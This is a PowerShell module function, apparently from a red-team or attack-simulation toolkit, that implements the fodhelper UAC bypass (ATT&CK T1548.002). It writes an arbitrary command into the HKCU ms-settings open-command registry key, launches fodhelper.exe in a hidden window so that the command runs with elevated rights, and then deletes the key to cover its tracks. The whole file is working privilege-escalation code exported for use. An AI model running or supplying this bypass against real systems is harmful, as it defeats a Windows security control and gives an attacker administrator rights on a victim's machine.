function Invoke-UACBypass {
    Param([string]$Command)
    
    Write-Host "[Privesc] Testing for Administrator privileges..." -ForegroundColor Yellow
    $currentPrincipal = New-Object Security.Principal.WindowsPrincipal([Security.Principal.WindowsIdentity]::GetCurrent())
    if ($currentPrincipal.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
        Write-Host "[Privesc] Already running as Administrator." -ForegroundColor Green
        return $true
    }

    Write-Host "[Privesc] Not Admin. Initiating Fodhelper UAC Bypass (T1548.002)..." -ForegroundColor Red
    
    $registryPath = "HKCU:\Software\Classes\ms-settings\Shell\Open\command"
    
    # Create the registry keys
    if (-not (Test-Path $registryPath)) {
        New-Item $registryPath -Force | Out-Null
    }
    
    # Set the command to execute our script with elevation
    # Note: Using DelegateExecute to trigger the bypass
    New-ItemProperty -Path $registryPath -Name "DelegateExecute" -Value "" -Force | Out-Null
    Set-ItemProperty -Path $registryPath -Name "(default)" -Value $Command -Force | Out-Null
    
    Write-Host "[Privesc] Registry modified. Spawning elevated process..." -ForegroundColor Gray
    Start-Process "C:\Windows\System32\fodhelper.exe" -WindowStyle Hidden
    
    # Cleanup (In a real attack, this happens after execution, here we give it a moment)
    Start-Sleep -Seconds 3
    Remove-Item "HKCU:\Software\Classes\ms-settings" -Recurse -Force -ErrorAction SilentlyContinue
    
    Write-Host "[Privesc] Elevation attempt dispatched. Original process exiting." -ForegroundColor Cyan
    exit
}

Export-ModuleMember -Function Invoke-UACBypass
